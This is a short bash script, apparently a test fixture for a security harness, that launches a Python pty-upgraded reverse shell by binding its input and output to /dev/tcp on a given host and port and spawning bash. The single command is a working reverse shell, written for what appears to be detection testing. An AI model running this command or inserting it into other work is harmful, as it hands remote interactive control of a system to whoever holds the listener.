#!/usr/bin/bash
# revshell_py.sh HOST PORT TOKEN: the Python pty shell, for the reverse-shell row: python3
# becomes the process with fds 0-2 on a TCP socket to the harness's holding listener and
# spawns bash on a pty, as an upgraded reverse shell does. The token is in its argv.
exec /usr/bin/python3 -c 'import pty; pty.spawn("/usr/bin/bash")' "$3" 0<>"/dev/tcp/$1/$2" 1>&0 2>&0
